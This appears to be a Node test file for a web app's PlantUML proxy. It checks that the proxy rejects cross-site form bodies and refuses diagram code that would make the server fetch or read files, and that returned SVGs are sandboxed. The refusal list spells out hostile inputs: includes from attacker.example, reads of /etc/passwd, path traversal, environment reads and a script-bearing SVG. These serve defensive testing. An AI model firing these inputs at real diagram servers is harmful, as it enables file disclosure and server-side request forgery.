// The PlantUML proxy (security review, input F7): JSON only, nothing that
// makes the diagram server fetch or read, and an SVG that can do nothing
// when opened on this origin.
//
// The "diagram server" is an HTTP server on this machine
// (COMPASSDOCS_PLANTUML_SERVER points at it); nothing leaves it. It answers
// with an SVG that carries a script, the worst an upstream could send.
//
// No database. Run: npx tsx --tsconfig ./tsconfig.test.json --test test/sec-plantuml.test.ts

import { test, describe, before, after } from "node:test";
import assert from "node:assert/strict";
import { createServer, type Server } from "node:http";
import { PLANTUML_SVG_CSP, plantumlRefusal } from "../src/lib/plantuml";

const SVG = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script><text>diagram</text></svg>';

let server: Server;
let upstreamHits = 0;
let POST: (req: Request) => Promise<Response>;
const savedServer = process.env.COMPASSDOCS_PLANTUML_SERVER;

let n = 0;
/** A request from its own address each time, so the per-address limit never interferes. */
function post(body: string, contentType: string | null): Request {
  const headers: Record<string, string> = { "x-forwarded-for": `198.51.100.${(n++ % 250) + 1}` };
  if (contentType) headers["content-type"] = contentType;
  return new Request("http://app.sec.test/api/plantuml", { method: "POST", headers, body });
}
const json = (code: string, dark = false) => post(JSON.stringify({ code, dark }), "application/json");

before(async () => {
  server = createServer((_rq, rs) => {
    upstreamHits++;
    rs.writeHead(200, { "content-type": "image/svg+xml" });
    rs.end(SVG);
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", () => r()));
  process.env.COMPASSDOCS_PLANTUML_SERVER = `http://127.0.0.1:${(server.address() as { port: number }).port}/plantuml`;
  ({ POST } = await import("../src/app/api/plantuml/route"));
});

after(async () => {
  if (savedServer === undefined) delete process.env.COMPASSDOCS_PLANTUML_SERVER;
  else process.env.COMPASSDOCS_PLANTUML_SERVER = savedServer;
  await new Promise<void>((r) => server.close(() => r()));
});

describe("the PlantUML proxy", () => {
  test("only application/json is read: a cross-site form's body is refused", async () => {
    const formBody = `{"code":"Alice -> Bob","x":"="}`; // what <form enctype="text/plain"> can send
    for (const type of ["text/plain", "application/x-www-form-urlencoded", "multipart/form-data; boundary=x", null, "text/json", "application/jsonp"]) {
      const res = await POST(post(formBody, type));
      assert.equal(res.status, 415, String(type));
    }
    assert.equal(upstreamHits, 0, "nothing was sent to the diagram server");
    assert.equal((await POST(post(formBody, "application/json; charset=utf-8"))).status, 200);
    assert.equal(upstreamHits, 1);
  });

  test("text that makes the diagram server fetch or read is refused before it is sent", async () => {
    const before = upstreamHits;
    const refused = [
      "!include https://attacker.example/x.puml",
      "  !include /etc/passwd",
      "\t!includeurl https://attacker.example/x.puml",
      "!include_many https://attacker.example/*.puml",
      "!include_once ../secrets.puml",
      "!includesub file.puml!PART",
      "!INCLUDE https://attacker.example/x.puml",
      "! include https://attacker.example/x.puml",
      "!include <C4/../../../etc/passwd>",
      "!include <C4/C4_Container> https://attacker.example/x",
      "/' a note '/ !include https://attacker.example/x.puml",
      "/' two\nlines '/!include /etc/passwd",
      "!import archive.zip",
      "!theme spacelab from https://attacker.example/themes",
      '!$data = %load_json("https://attacker.example/data.json")',
      '!$home = %getenv("HOME")',
      "Alice -> Bob : <img:https://attacker.example/pixel.png>",
      'Alice -> Bob : <img src="http://10.0.0.5/admin">',
      "Alice -> Bob : <IMG:file:///etc/hostname>",
      "@startuml\nAlice -> Bob\n!include https://attacker.example/x.puml\n@enduml",
      "@startuml\r\n!include https://attacker.example/x.puml\r\n@enduml",
    ];
    for (const code of refused) {
      assert.ok(plantumlRefusal(code), `refused: ${code}`);
      const res = await POST(json(code));
      assert.equal(res.status, 400, code);
      assert.match((await res.json()).error, /isn't rendered here/);
    }
    assert.equal(upstreamHits, before, "none of them reached the diagram server");
  });

  test("ordinary diagrams, the standard library and built-in themes still render", async () => {
    const fine = [
      "Alice -> Bob : hello",
      "@startuml\n!include <C4/C4_Container>\nPerson(a, \"A\")\n@enduml",
      "@startuml\r\n!include <C4/C4_Container>\r\n!include <awslib/AWSCommon>\r\n@enduml",
      "!include_many <tupadr3/common>",
      "!theme cyborg\nAlice -> Bob",
      "!pragma teoz true\nAlice -> Bob : we include everyone, from here",
      "Alice -> Bob : <img:data:image/png;base64,iVBORw0KGgo=>",
      "note left : the !include directive is described here\nAlice -> Bob : imported goods",
    ];
    for (const code of fine) {
      assert.equal(plantumlRefusal(code), null, code);
      const res = await POST(json(code));
      assert.equal(res.status, 200, code);
      assert.equal(await res.text(), SVG);
    }
  });

  test("the SVG is served so that it can do nothing on this origin, fresh or cached", async () => {
    const hitsBefore = upstreamHits;
    const code = `Alice -> Bob : policy ${Date.now()}`;
    for (const label of ["fresh", "cached"]) {
      const res = await POST(json(code, true));
      assert.equal(res.status, 200, label);
      assert.equal(res.headers.get("content-type"), "image/svg+xml", label);
      assert.equal(res.headers.get("content-security-policy"), "default-src 'none'; style-src 'unsafe-inline'; sandbox", label);
      assert.equal(res.headers.get("x-content-type-options"), "nosniff", label);
    }
    assert.equal(upstreamHits, hitsBefore + 1, "the second answer came from the cache");
    assert.equal(PLANTUML_SVG_CSP, "default-src 'none'; style-src 'unsafe-inline'; sandbox");
  });

  test("next.config.js states the same policy for the path, after the general rule", async () => {
    // eslint-disable-next-line @typescript-eslint/no-require-imports
    const config = require("../next.config.js") as { headers: () => Promise<{ source: string; has?: unknown[]; headers: { key: string; value: string }[] }[]> };
    const rules = await config.headers();
    const general = rules.findIndex((r) => r.source === "/((?!addin).*)");
    const own = rules.findIndex((r) => r.source === "/api/plantuml");
    assert.ok(general >= 0 && own > general, "the path's rule comes after the general one, so it wins");
    const h = new Map(rules[own].headers.map((x) => [x.key, x.value]));
    assert.equal(h.get("Content-Security-Policy"), PLANTUML_SVG_CSP);
    assert.equal(h.get("X-Content-Type-Options"), "nosniff");
    assert.equal(rules[own].has, undefined, "for every request to the path");
  });

  test("the refusal patterns are cheap on 20,000 characters of their own triggers", () => {
    for (const unit of ["!include ", " \t", "!theme x ", "<img", "!include <a/", "!", "\n!\n"]) {
      const text = unit.repeat(Math.ceil(20_000 / unit.length));
      const t = performance.now();
      plantumlRefusal(text);
      const ms = performance.now() - t;
      assert.ok(ms < 200, `${JSON.stringify(unit)}: ${ms.toFixed(0)} ms`);
    }
  });
});
